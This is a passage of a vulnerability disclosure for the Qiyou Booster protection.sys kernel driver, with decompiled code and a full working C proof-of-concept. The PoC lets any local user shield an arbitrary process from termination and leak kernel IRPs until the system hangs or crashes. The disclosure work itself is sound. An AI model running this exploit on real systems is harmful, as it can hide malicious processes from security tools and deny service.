# Qiyou Booster protection.sys Kernel Driver \\.\MyProtectionDriver — Arbitrary Process Protection Toggle and IRP-Leak Denial of Service

Vulnerability type: Local security boundary bypass / local denial of service (improper access control in a kernel driver, CWE-732 / CWE-862 / CWE-772)

Product: Chengdu Junyun Technology Co., Ltd. — Qiyou Booster (奇游加速器)

Affected version: 7.4.1.337 (tested installer `QiYouInstaller_7.4.1_337_channel10.exe`, 110,614,056 bytes, SHA-256 `6db6a03d423d3a3e8a093a594c6f0b7bc978826abe519356a44ba8ab5eaaac45`, Authenticode Valid, signer CN=Chengdu Junyun Technology Co., Ltd.; the `driver\driver_x64\protection.sys` inside the installer is byte-identical to the sample analysed here)

(Driver file `protection.sys`, x64, 20,632 bytes, SHA-256 `c132c3329484ab92e8eea9f8cadd45ce49313af7be421f01310ad4fdbd93dd73`, PE timestamp 2025-07-07 16:42:29 UTC, PDB path `E:\work_gitee\ProtectProcessByKernel\x64\Win8.1Release\protection.pdb`, digital signature Valid, CN="Microsoft Windows Hardware Compatibility Publisher" (WHQL), service name `MyProtectionDriver`, device `\Device\MyProtectionDriver`, symbolic link `\DosDevices\MyProtectionDriver`, user-mode path `\\.\MyProtectionDriver`)

Prerequisites: `protection.sys` is loaded on the target machine (running Qiyou Booster installs and starts it through the product's built-in `drivermanger` module as the `MyProtectionDriver` service; if the product is not installed, an administrator can place an identical-hash copy at `C:\Windows\System32\drivers\protection.sys`, register it with `sc create MyProtectionDriver type= kernel start= demand binPath= C:\Windows\System32\drivers\protection.sys`, and load it with `sc start MyProtectionDriver`). The attacker is any local standard user; no administrator privileges and no user interaction are required.

Contact: +86 13314692694

Proof-of-concept video: [Qiyou_protection_demo.mp4](./Qiyou_protection_demo.mp4)

Vendor evidence: Chengdu Junyun Technology Co., Ltd.

![image-20261219152716158](./Qiyou_Booster_protection.sys_MyProtectionDriver_EN.assets/image-20261219152716158.png)

![image-20261219153020775](./Qiyou_Booster_protection.sys_MyProtectionDriver_EN.assets/image-20261219153020775.png)

## 1. Description

Qiyou Booster (QiYou) is a Windows game-acceleration product from Chengdu Junyun Technology. Its installer ships a kernel driver named `protection.sys` under `driver\driver_x64\` (service name `MyProtectionDriver`, compiled on 2025-07-07, signed by Microsoft's WHQL programme). In `DriverEntry` (`0x140001100` → `0x140001000`) the driver creates the control device `\Device\MyProtectionDriver` with `IoCreateDevice` and links it as `\DosDevices\MyProtectionDriver`, i.e. `\\.\MyProtectionDriver` from user mode:

```c
NTSTATUS sub_140001000(PDRIVER_OBJECT DriverObject)
{
    DbgPrint("__mypro_:Creating I/O device! name: %ws\n", L"\\Device\\MyProtectionDriver");

    NTSTATUS status = IoCreateDevice(
        DriverObject,
        0,                                   // DeviceExtensionSize
        &g_DeviceName,                       // L"\\Device\\MyProtectionDriver"
        FILE_DEVICE_UNKNOWN,                 // 0x22
        FILE_DEVICE_SECURE_OPEN,             // 0x100
        FALSE,                               // Exclusive
        &g_DeviceObject);
    if (!NT_SUCCESS(status)) {
        DbgPrint("__mypro_:IoCreateDevice() failed!\n");
        return 0;
    }

    g_DeviceObject->Flags |= DO_BUFFERED_IO;          // 0x4
    g_DeviceObject->Flags &= ~DO_DEVICE_INITIALIZING; // clear 0x80

    RtlInitUnicodeString(&g_SymbolicLinkName, L"\\DosDevices\\MyProtectionDriver");
    status = IoCreateSymbolicLink(&g_SymbolicLinkName, &g_DeviceName);
    if (!NT_SUCCESS(status)) {
        DbgPrint("__mypro_:IoCreateSymbolicLink() failed!\n");
        return 0;
    }
    DbgPrint("__mypro_:Symbolic link created!: %ws -> %ws\n", ...);
    return 1;
}
```

> [Figure: IDA decompilation of sub_140001000 (0x140001000) — IoCreateDevice creates \Device\MyProtectionDriver]
>
> ![image-20261219153157328](./Qiyou_Booster_protection.sys_MyProtectionDriver_EN.assets/image-20261219153157328.png)
>
> ![image-20261219153214772](./Qiyou_Booster_protection.sys_MyProtectionDriver_EN.assets/image-20261219153214772.png)
>
> ![image-20261219153223416](./Qiyou_Booster_protection.sys_MyProtectionDriver_EN.assets/image-20261219153223416.png)

`IoCreateDevice` has no security-descriptor argument, and the driver does not use `IoCreateDeviceSecure`, so the device inherits the system default DACL. The SDDL measured on the loaded device is:

```
O:BAG:SYD:(A;;0x1201bf;;;WD)(A;;FA;;;SY)(A;;FA;;;BA)(A;;0x1200a9;;;RC)
```

`WD` (Everyone) is granted `0x1201bf` (the mapped `GENERIC_READ|GENERIC_WRITE|GENERIC_EXECUTE` bits), so any standard user can open `\\.\MyProtectionDriver` with `GENERIC_READ|GENERIC_WRITE`. `FILE_DEVICE_SECURE_OPEN` only means the name is checked against the DACL at open time; it does not compensate for a DACL that grants Everyone read/write access.

> [Figure: IDA disassembly of sub_140001000 — device flags and IoCreateSymbolicLink]
>
> ![image-20261219153437337](./Qiyou_Booster_protection.sys_MyProtectionDriver_EN.assets/image-20261219153437337.png)

`sub_140001100` registers the WDM dispatch table, initialises the device/symbolic-link names (`sub_1400010CC`) and calls `sub_140001000`:

```c
DriverObject->DriverUnload      = (PDRIVER_UNLOAD)sub_1400011B0;   // 0x1400011B0
DriverObject->MajorFunction[0]  = (PDRIVER_DISPATCH)sub_1400012F0; // IRP_MJ_CREATE
DriverObject->MajorFunction[2]  = (PDRIVER_DISPATCH)sub_1400012D0; // IRP_MJ_CLOSE
DriverObject->MajorFunction[4]  = (PDRIVER_DISPATCH)sub_140001260; // IRP_MJ_WRITE
for (i = 0; i < 27; ++i)                                            // all others
    DriverObject->MajorFunction[i] = (PDRIVER_DISPATCH)sub_140001310;
DriverObject->MajorFunction[0] = sub_1400012F0;                     // re-apply 0/2/4
DriverObject->MajorFunction[2] = sub_1400012D0;
DriverObject->MajorFunction[4] = sub_140001260;
sub_1400010CC();        // RtlInitUnicodeString(device name / symbolic-link name)
sub_140001000(DriverObject);
```

> [Figure: IDA decompilation of sub_140001100 (0x140001100) — MajorFunction dispatch table]
>
> ![image-20261219153419385](./Qiyou_Booster_protection.sys_MyProtectionDriver_EN.assets/image-20261219153419385.png)

User data is handled by the `IRP_MJ_WRITE` routine `sub_140001260`. It takes the caller's buffer from `Irp->AssociatedIrp.SystemBuffer` and the length from the current `IO_STACK_LOCATION->Parameters.Write.Length`, then passes them to `sub_140001328`. The routine **never calls `IofCompleteRequest`/`IoCompleteRequest`, never sets `Irp->IoStatus`, and does not return a pending/completion arrangement**; it simply returns 0:

```c
NTSTATUS sub_140001260(PDEVICE_OBJECT DeviceObject, PIRP Irp)
{
    DbgPrint("__mypro_:Buffered_Write() called!\n");

    PIO_STACK_LOCATION stack = IoGetCurrentIrpStackLocation(Irp);   // [Irp+0xB8]
    if (!stack) {
        DbgPrint("__mypro_:Invalid IRP stack pointer!\n");
        return 0;
    }

    PVOID buffer = Irp->AssociatedIrp.SystemBuffer;                 // [Irp+0x18]
    if (!buffer) {
        DbgPrint("__mypro_:Buffer is a NULL pointer!\n");
        return 0;
    }

    ULONG length = stack->Parameters.Write.Length;                  // [stack+0x8]
    sub_140001328(buffer, length);

    DbgPrint("__mypro_:Message received: size: %u, msg: %s\n", length, buffer);
    return 0;   // no IoStatus, no IoCompleteRequest
}
```

> [Figure: IDA decompilation of sub_140001260 (0x140001260) — IRP_MJ_WRITE reads SystemBuffer/Write.Length and returns 0]
>
> ![image-20261219153455879](./Qiyou_Booster_protection.sys_MyProtectionDriver_EN.assets/image-20261219153455879.png)

`sub_140001328` implements a minimal "write-is-command" protocol:

```c
void sub_140001328(unsigned char *buf, ULONG len)
{
    if (len == 1 && buf[0] == 'd') {          // 0x64
        sub_14000141C();                       // disable_protection
        return;
    }
    if (len == 5 && buf[0] == 'e') {          // 0x65
        ULONG pid = *(ULONG *)(buf + 1);
        DbgPrint("__mypro_:Got it! Target pid: %i\n", pid);
        BOOLEAN ok = sub_14000144C(pid);       // enable_protection
        DbgPrint(ok ? "__mypro_:enable_protection() succeed!\n"
                    : "__mypro_:enable_protection() failed!\n");
    }
}
```

> [Figure: IDA decompilation of sub_140001328 (0x140001328) — 'd' / 'e'+PID command parser]
>
> ![image-20261219153518016](./Qiyou_Booster_protection.sys_MyProtectionDriver_EN.assets/image-20261219153518016.png)

- `'d'` (one byte) enters `sub_14000141C`: if the global callback handle `g_CallbackHandle` (`0x140004098`) is non-NULL, it calls `ObUnRegisterCallbacks` and clears it, **disabling process protection**;
- `'e'` + a 4-byte PID (five bytes) enters `sub_14000144C`: it stores the PID in the global `g_TargetPid` (`0x1400040A0`) and registers an `ObRegisterCallbacks` process callback with altitude `"301000"`; the pre-operation callback is `sub_140001390` and the registration context points to `g_TargetPid`.

> [Figure: IDA decompilation of sub_14000141C (0x14000141C) — ObUnRegisterCallbacks disables protection]
>
> ![image-20261219153531820](./Qiyou_Booster_protection.sys_MyProtectionDriver_EN.assets/image-20261219153531820.png)

```c
BOOLEAN sub_14000144C(ULONG pid)
{
    g_TargetPid = pid;
    if ((int)pid <= 0) {
        DbgPrint("__mypro_:Invalid PID: %d\n", pid);
        return FALSE;
    }
    if (g_CallbackHandle) {
        DbgPrint("__mypro_:Callbacks already registered, unregistering first\n");
        ObUnRegisterCallbacks(g_CallbackHandle);
        g_CallbackHandle = NULL;
    }

    OB_OPERATION_REGISTRATION op = {0};
    OB_CALLBACK_REGISTRATION reg = {0};

    op.ObjectType   = PsProcessType;
    op.Operations   = OB_OPERATION_HANDLE_CREATE;     // 1
    op.PreOperation = sub_140001390;                  // 0x140001390
    op.PostOperation = NULL;

    RtlInitUnicodeString(&reg.Altitude, L"301000");
    reg.Version                    = OB_FLT_REGISTRATION_VERSION;  // 0x100
    reg.OperationRegistrationCount = 1;
    reg.RegistrationContext        = &g_TargetPid;
    reg.OperationRegistration      = &op;

    NTSTATUS status = ObRegisterCallbacks(&reg, &g_CallbackHandle);
    if (status == STATUS_FLT_INSTANCE_ALTITUDE_COLLISION) {         // 0xC01C0011
        DbgPrint("__mypro_:Error: Altitude collision - trying different altitude\n");
        RtlInitUnicodeString(&reg.Altitude, L"302000");
        status = ObRegisterCallbacks(&reg, &g_CallbackHandle);
    }
    if (!NT_SUCCESS(status)) {
        DbgPrint("__mypro_:ObRegisterCallbacks() failed! status: 0x%X (%d)\n", status, status);
        return FALSE;
    }
    return TRUE;
}
```

> [Figure: IDA decompilation of sub_14000144C (0x14000144C) — fills OB_CALLBACK_REGISTRATION and calls ObRegisterCallbacks]
>
> ![image-20261219160911424](./Qiyou_Booster_protection.sys_MyProtectionDriver_EN.assets/image-20261219160911424.png)

The PreOperation callback `sub_140001390` intercepts handle creation for the target PID. It skips the target process itself and kernel handles, compares `PsGetProcessId(Object)` with `g_TargetPid`, and clears `Parameters->CreateHandleInformation.DesiredAccess` to zero on a match:

```c
OB_PREOP_CALLBACK_STATUS sub_140001390(PVOID RegistrationContext,
                                       POB_PRE_OPERATION_INFORMATION Info)
{
    PEPROCESS target  = (PEPROCESS)Info->Object;       // [Info+0x8]
    PEPROCESS current = IoGetCurrentProcess();
    HANDLE targetPid  = PsGetProcessId(target);
    PsGetProcessId(current);                            // used only for DbgPrint

    if (current != target &&                            // not the target itself
        !Info->KernelHandle &&                          // not a kernel handle
        (ULONG_PTR)targetPid == *(ULONG *)RegistrationContext) {   // matches g_TargetPid
        Info->Parameters->CreateHandleInformation.DesiredAccess = 0; // [Info+0x20]
        DbgPrint("Operation blocked ...\n");
    }
    return OB_PREOP_SUCCESS;
}
```

> [Figure: IDA decompilation of sub_140001390 (0x140001390) — clears DesiredAccess when g_TargetPid matches]
>
> ![image-20261219153714417](./Qiyou_Booster_protection.sys_MyProtectionDriver_EN.assets/image-20261219153714417.png)

(The structure offsets match WDK 10.0.26100 `wdm.h`: `OB_PRE_OPERATION_INFORMATION` has `Operation` at +0, `Flags/KernelHandle` at +4, `Object` at +8 and `Parameters` at +0x20; `OB_OPERATION_REGISTRATION` has `ObjectType` at +0, `Operations` at +8 and `PreOperation` at +0x10.)

This yields two capabilities:

1. **Arbitrary process-protection toggle.** Any local user can write five bytes `'e' + PID` to `\\.\MyProtectionDriver` and make the driver register a process-handle callback for **any PID**. After that, every user-mode process (Task Manager, AV/EDR user-mode components, etc.) that calls `OpenProcess` on the target gets `DesiredAccess` cleared to zero, so `TerminateProcess` fails. Writing one byte `'d'` immediately calls `ObUnRegisterCallbacks` and disables the protection.
2. **User-triggerable denial of service.** The write dispatch routine does not complete its IRP (the create/close/default routines also lack completion code). Each `WriteFile` leaves the IRP uncompleted and the file/device object references unreleased; the writing thread blocks in kernel mode on exit/`CloseHandle`, and the leaked IRP keeps DeviceObject/DriverObject references alive, so `sc stop MyProtectionDriver` stays in `STOP_PENDING` and the driver cannot be unloaded without a reboot. In our test, merely opening/closing the device (`info`, no write) returned normally; the stable hang occurs after a write.

A review of the `protection.sys` import table (12 `ntoskrnl.exe` imports: `IoDeleteSymbolicLink`, `IoGetCurrentProcess`, `ObRegisterCallbacks`, `IoDeleteDevice`, `PsGetProcessId`, `PsProcessType`, `IoCreateSymbolicLink`, `RtlCopyUnicodeString`, `IoCreateDevice`, `DbgPrint`, `ObUnRegisterCallbacks`, `RtlInitUnicodeString`) shows none of the security-decision or IRP-completion APIs: there is no `SeAccessCheck`, `SeTokenIsAdmin`, `PsReferencePrimaryToken`, `ZwQueryInformationToken`, `ExGetPreviousMode`, `RtlEqualSid`, and no `IofCompleteRequest`/`IoCompleteRequest`. The device is not created with `IoCreateDeviceSecure` either.

> [Figure: IDA Imports window — no SeAccessCheck, token check or IofCompleteRequest]
>
> ![image-20261219153738366](./Qiyou_Booster_protection.sys_MyProtectionDriver_EN.assets/image-20261219153738366.png)

Tested as a local user, `CreateFileW(L"\\\\.\\MyProtectionDriver", GENERIC_READ|GENERIC_WRITE, ...)` succeeds and the device SDDL grants Everyone `0x1201bf`:

> [Figure: PoC `info` — CreateFileW(RW) succeeds and prints the SDDL]
>
> ![image-20261219160357945](./Qiyou_Booster_protection.sys_MyProtectionDriver_EN.assets/image-20261219160357945.png)

The `demo` flow (protect a victim process → try to terminate → unprotect → try again) produces:

```
[*] 受害进程 PID = <pid>
[*] 保护受害进程...
[+] WriteFile(5 字节) ok=1 err=0
[*] OpenProcess(PROCESS_TERMINATE) = ...
[*] TerminateProcess 结果 ok=0 err=5  <- expected denial (5)
[*] 解除保护...
[+] WriteFile(1 字节) ok=1 err=0
[*] 再次 OpenProcess = ...
[*] 再次 TerminateProcess ok=1 err=0  <- expected success
```

> [Figure: PoC `demo` — TerminateProcess is denied (5) while protected and succeeds after unprotect]
>
> ![image-20261219160422029](./Qiyou_Booster_protection.sys_MyProtectionDriver_EN.assets/image-20261219160422029.png)

An additional defect in the same routine: after command parsing, `sub_140001260` calls `DbgPrint("...msg: %s\n", buffer)` on the raw user buffer. `METHOD_BUFFERED` only guarantees `SystemBuffer` has `InputBufferLength` bytes and does not guarantee a `NUL` terminator; a write without a `NUL` makes the kernel read past the pool allocation (kernel pool out-of-bounds read, potentially exposing adjacent pool data in debug output and, in rare cross-page cases, triggering a bugcheck). This is a lower-severity issue but should be fixed together with the rest.

## 2. Exploit Script

```c
// poc_qiyou_protection.c
// Local vulnerability verification tool for the Qiyou Booster protection.sys driver.
//
// Device: \\.\MyProtectionDriver (writable by Everyone; no administrator required)
// Commands: one byte 'd' = disable protection; five bytes 'e' + DWORD PID = protect the given process
//
// Build (x64):
//   x86_64-w64-mingw32-gcc -O2 -municode -o poc_qiyou_protection.exe poc_qiyou_protection.c -ladvapi32
//
// Usage:
//   poc_qiyou_protection.exe info              show device permissions
//   poc_qiyou_protection.exe protect <pid>     protect the given PID (the writer blocks afterwards; see below)
//   poc_qiyou_protection.exe unprotect         disable protection
//   poc_qiyou_protection.exe demo              full demo: protect -> cannot kill -> unprotect -> can kill
//   poc_qiyou_protection.exe victim            internal: a long-sleeping process
//   poc_qiyou_protection.exe leak <count>      internal: repeated writes to trigger kernel IRP leaks (DoS)
//
// IMPORTANT: the driver never calls IofCompleteRequest. Every write leaves the *writing process*
//            blocked in kernel mode (observed to exit by itself after about 10 minutes in our test).
//            Therefore protect/unprotect are executed in child processes.

#define _WIN32_WINNT 0x0600
#include <windows.h>
#include <aclapi.h>
#include <sddl.h>
#include <stdio.h>
#include <wchar.h>
#include <stdlib.h>

#define DEV_PATH L"\\\\.\\MyProtectionDriver"

static FILE *g_log;

// Wide-character output: the console path uses WriteConsoleW (independent of the CRT locale /
// code page), while redirected output and the log file use UTF-8. This avoids Chinese text being
// truncated to just the "[*]" prefix by vwprintf under the default locale.
static void logw(const wchar_t *fmt, ...)
{
    wchar_t wbuf[2048];
    va_list ap;
    va_start(ap, fmt);
    _vsnwprintf(wbuf, 2047, fmt, ap);
    wbuf[2047] = L'\0';
    va_end(ap);

    HANDLE hOut = GetStdHandle(STD_OUTPUT_HANDLE);
    DWORD mode = 0;
    if (hOut != INVALID_HANDLE_VALUE && GetConsoleMode(hOut, &mode)) {
        DWORD written = 0;
        WriteConsoleW(hOut, wbuf, (DWORD)wcslen(wbuf), &written, NULL);
    } else {
        char utf8[8192];
        int n = WideCharToMultiByte(CP_UTF8, 0, wbuf, -1, utf8, sizeof(utf8), NULL, NULL);
        if (n > 1) {
            fwrite(utf8, 1, (size_t)(n - 1), stdout);
            fflush(stdout);
        }
    }

    if (g_log) {
        char utf8[8192];
        int n = WideCharToMultiByte(CP_UTF8, 0, wbuf, -1, utf8, sizeof(utf8), NULL, NULL);
        if (n > 1) {
            fwrite(utf8, 1, (size_t)(n - 1), g_log);
            fflush(g_log);
        }
    }
}

static HANDLE open_device(DWORD access)
{
    return CreateFileW(DEV_PATH, access,
                       FILE_SHARE_READ | FILE_SHARE_WRITE, NULL,
                       OPEN_EXISTING, 0, NULL);
}

static void print_sddl(HANDLE h)
{
    PSECURITY_DESCRIPTOR sd = NULL;
    if (GetSecurityInfo(h, SE_KERNEL_OBJECT,
                        OWNER_SECURITY_INFORMATION | GROUP_SECURITY_INFORMATION | DACL_SECURITY_INFORMATION,
                        NULL, NULL, NULL, NULL, &sd) == ERROR_SUCCESS) {
        LPWSTR s = NULL;
        if (ConvertSecurityDescriptorToStringSecurityDescriptorW(
                sd, SDDL_REVISION_1,
                OWNER_SECURITY_INFORMATION | GROUP_SECURITY_INFORMATION | DACL_SECURITY_INFORMATION,
                &s, NULL)) {
            logw(L"设备 SDDL: %ls\n", s);
            LocalFree(s);
        }
        LocalFree(sd);
    }
}

// Send a command. We intentionally do not call CloseHandle: the driver does not complete the
// CLOSE IRP, so closing the handle is very likely to block the current process.
static BOOL send_cmd(const void *buf, DWORD len)
{
    HANDLE h = open_device(GENERIC_READ | GENERIC_WRITE);
    if (h == INVALID_HANDLE_VALUE) {
        logw(L"[-] 打开设备失败: %lu\n", GetLastError());
        return FALSE;
    }
    DWORD wr = 0;
    BOOL ok = WriteFile(h, buf, len, &wr, NULL);
    logw(L"[%ls] WriteFile(%lu 字节) ok=%d err=%lu\n",
         ok ? L"+" : L"-", len, ok, ok ? 0 : GetLastError());
    return ok;
}

static int cmd_info(void)
{
    HANDLE h = open_device(GENERIC_READ | GENERIC_WRITE);
    logw(L"[*] CreateFileW(RW) = %p  err=%lu\n", h,
         h == INVALID_HANDLE_VALUE ? GetLastError() : 0);
    if (h == INVALID_HANDLE_VALUE)
        return 1;
    print_sddl(h);
    logw(L"[*] 本进程可读写该设备 —— 无需管理员权限\n");
    CloseHandle(h);
    return 0;
}

static int cmd_protect(DWORD pid)
{
    unsigned char buf[5];
    buf[0] = 'e';
    memcpy(buf + 1, &pid, 4);
    logw(L"[*] 发送保护命令: PID=%lu\n", pid);
    return send_cmd(buf, sizeof(buf)) ? 0 : 1;
}

static int cmd_unprotect(void)
{
    unsigned char c = 'd';
    logw(L"[*] 发送解除命令\n");
    return send_cmd(&c, 1) ? 0 : 1;
}

// Start a child process running the given command; the parent does not wait for it
// (the child blocks in kernel mode because of the leaked IRP).
static void spawn_self(const wchar_t *args, DWORD waitMs)
{
    wchar_t exe[MAX_PATH];
    GetModuleFileNameW(NULL, exe, MAX_PATH);
    wchar_t cmd[MAX_PATH * 2];
    _snwprintf(cmd, MAX_PATH * 2, L"\"%ls\" %ls", exe, args);

    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };
    if (CreateProcessW(NULL, cmd, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
        if (waitMs)
            WaitForSingleObject(pi.hProcess, waitMs);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    } else {
        logw(L"[-] 启动子进程失败: %lu\n", GetLastError());
    }
}

static int cmd_demo(void)
{
    wchar_t exe[MAX_PATH];
    GetModuleFileNameW(NULL, exe, MAX_PATH);

    // 1. Start the victim process.
    wchar_t cmd[MAX_PATH * 2];
    _snwprintf(cmd, MAX_PATH * 2, L"\"%ls\" victim", exe);
    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };
    if (!CreateProcessW(NULL, cmd, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
        logw(L"[-] 起受害进程失败: %lu\n", GetLastError());
        return 1;
    }
    DWORD victim = pi.dwProcessId;
    CloseHandle(pi.hThread);
    logw(L"[*] 受害进程 PID = %lu\n", victim);
    Sleep(500);

    // 2. Protect it (in a child process, because the writer will block).
    wchar_t arg[MAX_PATH];
    _snwprintf(arg, MAX_PATH, L"protect %lu", victim);
    logw(L"[*] 保护受害进程...\n");
    spawn_self(arg, 1500);

    // 3. Try to terminate it.
    HANDLE h = OpenProcess(PROCESS_TERMINATE | PROCESS_QUERY_LIMITED_INFORMATION, FALSE, victim);
    logw(L"[*] OpenProcess(PROCESS_TERMINATE) = %p err=%lu\n", h, h ? 0 : GetLastError());
    if (h) {
        BOOL ok = TerminateProcess(h, 1);
        logw(L"[*] TerminateProcess 结果 ok=%d err=%lu  <- 期望被拒绝(5)\n",
             ok, ok ? 0 : GetLastError());
        CloseHandle(h);
    }

    // 4. Disable protection.
    logw(L"[*] 解除保护...\n");
    spawn_self(L"unprotect", 1500);

    // 5. Try again.
    h = OpenProcess(PROCESS_TERMINATE | PROCESS_QUERY_LIMITED_INFORMATION, FALSE, victim);
    logw(L"[*] 再次 OpenProcess = %p err=%lu\n", h, h ? 0 : GetLastError());
    if (h) {
        BOOL ok = TerminateProcess(h, 1);
        logw(L"[*] 再次 TerminateProcess ok=%d err=%lu  <- 期望成功\n",
             ok, ok ? 0 : GetLastError());
        CloseHandle(h);
    }

    // Cleanup.
    h = OpenProcess(PROCESS_TERMINATE, FALSE, victim);
    if (h) { TerminateProcess(h, 1); CloseHandle(h); }
    return 0;
}

// Demonstrate the kernel IRP leak: every open+write leaks one IRP; the handle is not closed.
static int cmd_leak(int count)
{
    logw(L"[!] 将写入 %d 次，每次泄漏一个内核 IRP，可能导致池耗尽/蓝屏\n", count);
    for (int i = 0; i < count; i++) {
        HANDLE h = open_device(GENERIC_READ | GENERIC_WRITE);
        if (h == INVALID_HANDLE_VALUE) {
            logw(L"[-] 第 %d 次打开失败: %lu\n", i, GetLastError());
            return 1;
        }
        unsigned char c = 'd';
        DWORD wr = 0;
        WriteFile(h, &c, 1, &wr, NULL);
        // Intentionally do not close the handle.
        if ((i + 1) % 1000 == 0)
            logw(L"[*] 已泄漏 %d 个 IRP\n", i + 1);
    }
    logw(L"[*] 完成\n");
    return 0;
}

int wmain(int argc, wchar_t **argv)
{
    // Append console output to poc_qiyou_protection.log next to the executable (UTF-8 with BOM).
    WCHAR logpath[MAX_PATH];
    GetModuleFileNameW(NULL, logpath, MAX_PATH);
    WCHAR *slash = wcsrchr(logpath, L'\\');
    if (slash) wcscpy(slash + 1, L"poc_qiyou_protection.log");
    else wcscpy(logpath, L"poc_qiyou_protection.log");
    BOOL is_new = (GetFileAttributesW(logpath) == INVALID_FILE_ATTRIBUTES);
    g_log = _wfopen(logpath, L"ab");
    if (g_log && is_new) {
        fwrite("\xEF\xBB\xBF", 1, 3, g_log);   // UTF-8 BOM
        fflush(g_log);
    }

    if (argc < 2) {
        logw(L"用法: poc_qiyou_protection.exe info|protect <pid>|unprotect|demo|victim|leak <n>\n");
        return 2;
    }

    if (!_wcsicmp(argv[1], L"info"))      return cmd_info();
    if (!_wcsicmp(argv[1], L"protect"))   return argc >= 3 ? cmd_protect((DWORD)_wtoi(argv[2])) : 2;
    if (!_wcsicmp(argv[1], L"unprotect")) return cmd_unprotect();
    if (!_wcsicmp(argv[1], L"demo"))      return cmd_demo();
    if (!_wcsicmp(argv[1], L"victim"))    { Sleep(120000); return 0; }
    if (!_wcsicmp(argv[1], L"leak"))      return argc >= 3 ? cmd_leak(_wtoi(argv[2])) : 2;

    logw(L"未知参数\n");
    return 2;
}
```

# Code Analysis

## 1. Data flow

```
User-mode standard process (not a member of Administrators)
  |  CreateFileW(L"\\\\.\\MyProtectionDriver", GENERIC_READ | GENERIC_WRITE)
  |    -> the device SDDL grants Everyone 0x1201bf, open succeeds
  v
IRP_MJ_CREATE -> sub_1400012F0 (DbgPrint only, returns 0 without completing the IRP)
  |
  |  Path A: WriteFile(h, "e" + PID, 5)
  v
IRP_MJ_WRITE -> sub_140001260
  |  buffer = Irp->AssociatedIrp.SystemBuffer
  |  length = IO_STACK_LOCATION->Parameters.Write.Length
  v
sub_140001328
  |  length == 5 && buffer[0] == 'e'
  v
sub_14000144C(pid)
  |  g_TargetPid = pid
  |  ObRegisterCallbacks(PsProcessType, OB_OPERATION_HANDLE_CREATE,
  |                      PreOperation = sub_140001390,
  |                      Altitude = "301000",
  |                      RegistrationContext = &g_TargetPid)
  v
sub_140001390(RegistrationContext, Info)
  |  target = Info->Object; current = IoGetCurrentProcess()
  |  if (current != target && !Info->KernelHandle &&
  |      PsGetProcessId(target) == *(ULONG *)RegistrationContext)
  |      Info->Parameters->CreateHandleInformation.DesiredAccess = 0;
  v
Other user-mode processes cannot open a usable handle to the target PID
(OpenProcess/TerminateProcess fails with ACCESS_DENIED)

Path B: WriteFile(h, "d", 1)
  v
sub_140001328 -> sub_14000141C -> ObUnRegisterCallbacks(g_CallbackHandle)
  -> protection is disabled immediately

Common problem: sub_140001260 returns without writing Irp->IoStatus and without
calling IofCompleteRequest; the create/close/default routines also lack completion
code. In practice, simply opening/closing the device (info) returns normally; the
reproducible IRP leak comes from Write. The write IRP is never completed, the
calling thread blocks on exit/CloseHandle, and DeviceObject/DriverObject references
are never released.
```

## 2. Entry point and device object

- `DriverEntry` is at `0x140001100` (the PE entry point `0x140001740` is the KMDF/WDF loading wrapper: it calls `0x140007000` and jumps through `0x140001770` → `0x140001100`). The driver links against KMDF (it imports `WdfVersionBind/Unbind` from `WDFLDR.SYS` and has `.kmdfclassbind` sections) but uses the WDM path for device creation and IRP dispatch; it does not use `WdfDeviceCreate`/`WdfIoQueue` request completion.
- `sub_140001000` calls `IoCreateDevice` with `DeviceExtensionSize = 0`, `DeviceType = FILE_DEVICE_UNKNOWN (0x22)`, `DeviceCharacteristics = FILE_DEVICE_SECURE_OPEN (0x100)` and `Exclusive = FALSE`. `IoCreateDevice` has no security-descriptor parameter, and the code does not call `IoCreateDeviceSecure`, so the device inherits the default DACL and Everyone receives `0x1201bf`.
- `DO_BUFFERED_IO` is set, so the I/O manager allocates `SystemBuffer` for user input and copies `InputBufferLength` bytes; `DO_DEVICE_INITIALIZING` is cleared, so the device is openable as soon as `DriverEntry` returns.
- The symbolic link `\DosDevices\MyProtectionDriver` is created by `IoCreateSymbolicLink`; user mode reaches it as `\\.\MyProtectionDriver`.

## 3. Dispatch routines and command protocol

| MajorFunction | Index/offset | Handler | Behaviour | Completes IRP? |
|---|---|---|---|---|
| `IRP_MJ_CREATE` | 0 / `DriverObject+0x70` | `sub_1400012F0` | `DbgPrint("Create_DeviceIo() called!")`, `return 0` | No |
| `IRP_MJ_CLOSE` | 2 / `+0x80` | `sub_1400012D0` | `DbgPrint("Close_DeviceIo() called!")`, `return 0` | No |
| `IRP_MJ_WRITE` | 4 / `+0x90` | `sub_140001260` | parses `'d'` / `'e'+PID`, `return 0` | No |
| Others (including `IRP_MJ_DEVICE_CONTROL`) | remaining 27 entries | `sub_140001310` | `DbgPrint("Io_Unsupported() called!")`, `return 0` | No |
| `DriverUnload` | `DriverObject+0x68` | `sub_1400011B0` | `IoDeleteSymbolicLink` + `IoDeleteDevice` | — |

The command protocol has only two commands:

- `'d'` (one byte): disable protection. `sub_14000141C` checks `g_CallbackHandle` and, if non-NULL, calls `ObUnRegisterCallbacks` and clears it.
- `'e'` + a 4-byte little-endian PID (five bytes): enable protection. `sub_14000144C` stores the PID in `g_TargetPid` and registers an `OB_OPERATION_HANDLE_CREATE` callback for `PsProcessType`.

Neither command performs any caller identity check; `IRP_MJ_CREATE` does not check `RequestorMode`, the caller image or its signature.

## 4. ObRegisterCallbacks registration

- `op.ObjectType = PsProcessType`, `op.Operations = OB_OPERATION_HANDLE_CREATE (1)`, `op.PreOperation = sub_140001390`, `op.PostOperation = NULL` (WDK layout: `ObjectType` +0, `Operations` +8, `PreOperation` +0x10, `PostOperation` +0x18).
- `reg.Version = 0x100`, `reg.OperationRegistrationCount = 1`, `reg.Altitude = L"301000"`, `reg.RegistrationContext = &g_TargetPid`, `reg.OperationRegistration = &op`.
- If the call returns `STATUS_FLT_INSTANCE_ALTITUDE_COLLISION (0xC01C0011)`, the driver retries once with `L"302000"`; other errors are only logged and the function returns failure.
- Only one `g_CallbackHandle` and one `g_TargetPid` are stored globally, so only one PID can be protected at a time; sending `'e'` again unregisters the previous callback first.

The PreOperation callback's conditions:

1. `current != target`: the target process opening its own handle is not blocked;
2. `!Info->KernelHandle`: kernel handles are not blocked;
3. `PsGetProcessId(Info->Object) == *(ULONG *)RegistrationContext`: matches the protected PID;
